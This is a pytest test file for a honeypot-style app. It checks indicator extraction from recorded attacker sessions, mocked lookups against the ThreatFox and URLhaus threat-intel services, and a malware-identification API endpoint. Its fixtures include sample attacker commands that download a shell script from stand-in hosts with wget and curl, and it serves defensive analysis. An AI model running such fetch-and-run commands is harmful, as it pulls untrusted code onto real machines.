"""Tests for services/threatfox.py, services/urlhaus.py and the
identify-malware endpoint, with HTTP mocked."""

import json
from datetime import datetime, timezone
from types import SimpleNamespace
from unittest.mock import MagicMock, patch

import pytest
import requests

from api import sessions as sessions_api
from models import Session, db
from services import threatfox, urlhaus
from services.threatfox import MAX_IOCS, ThreatFoxService, extract_iocs
from services.urlhaus import UrlhausService
from utils.helpers import generate_id


def _resp(status=200, payload=None):
    r = MagicMock()
    r.status_code = status
    r.json.return_value = payload or {}
    return r


def _session_obj(commands):
    return SimpleNamespace(source_ip="203.0.113.5",
                           commands=json.dumps([{"command": c} for c in commands]))


class TestExtractIocs:
    def test_extracts_urls_ips_hashes(self):
        iocs = extract_iocs(_session_obj([
            "wget http://198.51.100.7:8080/x.sh; curl evil.example/a",
            "echo d41d8cd98f00b204e9800998ecf8427e",
        ]), limit=None)
        assert iocs[0] == "203.0.113.5"
        assert "http://198.51.100.7:8080/x.sh" in iocs
        assert "198.51.100.7:8080" in iocs
        assert "evil.example" in iocs
        assert "d41d8cd98f00b204e9800998ecf8427e" in iocs

    def test_capped(self):
        cmds = [f"wget http://host{i}.example/p" for i in range(500)]
        iocs = extract_iocs(_session_obj(cmds))
        assert len(iocs) == MAX_IOCS
        assert iocs[0] == "203.0.113.5"


class TestThreatFoxService:
    def test_parses_matches(self):
        payload = {"query_status": "ok", "data": [{
            "ioc": "1.2.3.4", "threat_type": "botnet_cc", "malware_printable": "Mirai",
            "confidence_level": 90, "first_seen": "2026", "tags": ["mirai"], "reference": None,
        }]}
        with patch.object(threatfox.requests, "post", return_value=_resp(payload=payload)) as post:
            matches = ThreatFoxService("k").search_ioc("1.2.3.4")
        assert matches[0]["malware"] == "Mirai"
        assert post.call_args.kwargs["timeout"] == threatfox.REQUEST_TIMEOUT_SECONDS

    @pytest.mark.parametrize("resp", [
        _resp(500),
        _resp(payload={"query_status": "no_result"}),
        _resp(payload={"query_status": "ok", "data": "nope"}),
    ])
    def test_non_matches(self, resp):
        with patch.object(threatfox.requests, "post", return_value=resp):
            assert ThreatFoxService("k").search_ioc("x") == []

    def test_network_error(self):
        with patch.object(threatfox.requests, "post", side_effect=requests.Timeout()):
            assert ThreatFoxService("k").search_ioc("x") == []

    def test_invalid_json(self):
        bad = _resp()
        bad.json.side_effect = ValueError()
        with patch.object(threatfox.requests, "post", return_value=bad):
            assert ThreatFoxService("k").search_ioc("x") == []


class TestUrlhausService:
    def test_url_and_hash_lookups_only(self):
        with patch.object(urlhaus.requests, "post",
                          return_value=_resp(payload={"query_status": "no_results"})) as post:
            UrlhausService("k").analyze_iocs([
                "1.2.3.4", "example.com", "http://x.example/a",
                "d41d8cd98f00b204e9800998ecf8427e",
            ])
        endpoints = [c.args[0] for c in post.call_args_list]
        assert endpoints == [f"{urlhaus._BASE_URL}/url/", f"{urlhaus._BASE_URL}/payload/"]

    def test_deadline_stops_new_requests(self):
        with patch.object(urlhaus.requests, "post") as post:
            assert UrlhausService("k").analyze_iocs(["http://x.example/a"], deadline=0) == []
            post.assert_not_called()

    def test_invalid_json(self):
        bad = _resp()
        bad.json.side_effect = ValueError()
        with patch.object(urlhaus.requests, "post", return_value=bad):
            assert UrlhausService("k").analyze_iocs(["http://x.example/a"]) == []


@pytest.fixture()
def session_id(app):
    with app.app_context():
        cmds = [{"command": f"wget http://h{i}.example/p", "timestamp": "t"} for i in range(100)]
        s = Session(id=generate_id(), source_ip="203.0.113.5", protocol="ssh",
                    start_time=datetime.now(timezone.utc), status="completed",
                    commands=json.dumps(cmds), commands_count=len(cmds),
                    keystrokes="[]", file_transfers="[]")
        db.session.add(s)
        db.session.commit()
        return s.id


@pytest.fixture()
def api_key(monkeypatch):
    monkeypatch.setattr(sessions_api.Config, "ABUSECH_API_KEY", "key")


class TestIdentifyMalware:
    def test_requires_key(self, client, session_id, monkeypatch):
        monkeypatch.setattr(sessions_api.Config, "ABUSECH_API_KEY", "")
        assert client.post(f"/api/sessions/{session_id}/identify-malware").status_code == 503

    def test_caps_iocs_and_stores_result(self, client, app, session_id, api_key):
        with patch.object(ThreatFoxService, "search_ioc", return_value=[]) as tf, \
                patch.object(UrlhausService, "analyze_iocs", return_value=[]):
            data = client.post(f"/api/sessions/{session_id}/identify-malware").get_json()
        assert tf.call_count == MAX_IOCS
        assert len(data["iocs_searched"]) == MAX_IOCS
        assert data["truncated"] is True
        with app.app_context():
            stored = json.loads(db.session.get(Session, session_id).threat_intel)
            assert stored["iocs_searched"] == data["iocs_searched"]

    def test_budget_stops_lookups(self, client, session_id, api_key, monkeypatch):
        monkeypatch.setattr(sessions_api, "ANALYSIS_BUDGET_SECONDS", 0)
        with patch.object(ThreatFoxService, "search_ioc", return_value=[]) as tf, \
                patch.object(UrlhausService, "analyze_iocs", return_value=[]) as uh:
            data = client.post(f"/api/sessions/{session_id}/identify-malware").get_json()
        assert tf.call_count == 0
        uh.assert_not_called()
        assert data["truncated"] is True

    def test_concurrent_request_conflicts(self, client, session_id, api_key):
        sessions_api._analysis_in_flight.add(session_id)
        try:
            resp = client.post(f"/api/sessions/{session_id}/identify-malware")
        finally:
            sessions_api._analysis_in_flight.discard(session_id)
        assert resp.status_code == 409

    def test_in_flight_released_after_error(self, client, session_id, api_key):
        with patch.object(ThreatFoxService, "search_ioc", side_effect=RuntimeError("x")):
            resp = client.post(f"/api/sessions/{session_id}/identify-malware")
        assert resp.status_code == 500
        assert session_id not in sessions_api._analysis_in_flight
